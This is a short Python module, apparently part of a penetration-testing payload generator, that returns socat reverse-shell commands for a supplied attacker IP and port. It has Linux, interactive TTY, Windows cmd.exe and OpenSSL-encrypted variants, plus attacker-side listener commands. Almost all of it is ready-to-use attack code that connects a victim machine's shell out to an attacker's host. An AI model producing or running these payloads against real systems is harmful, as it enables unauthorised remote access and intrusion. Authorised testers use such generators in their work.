"""
Socat reverse shell generators.
Author: Muhammad Shaban
"""


def generate(ip: str, port: int) -> dict:
    """Generate socat reverse shell payloads.

    Covers:
      - Linux: Basic EXEC:/bin/sh
      - Linux: TTY with PTY/stderr/sane for proper interactive shell
      - Windows: EXEC:cmd.exe,pipes
      - OpenSSL encrypted connection
      - Listener command (run on attacker)

    Args:
        ip: Attacker IP address
        port: Listener port

    Returns:
        dict: Mapping of variant names to payload strings
    """
    return {
        "socat_linux": f"socat TCP:{ip}:{port} EXEC:/bin/sh",
        "socat_linux_tty": (
            f"socat TCP:{ip}:{port} "
            f"EXEC:\"/bin/sh -li\",pty,stderr,sane"
        ),
        "socat_windows": (
            f"socat TCP:{ip}:{port} "
            f"EXEC:cmd.exe,pipes"
        ),
        "socat_openssl": (
            f"socat OPENSSL:{ip}:{port},verify=0 "
            f"EXEC:/bin/sh"
        ),
        "socat_fork_listener": (
            f"# Listener (run on attacker):\n"
            f"socat TCP-LISTEN:{port},fork STDOUT"
        ),
    }


def get_listener() -> str:
    """Get the listener command for socat shells."""
    return "socat TCP-LISTEN:{port},fork STDOUT"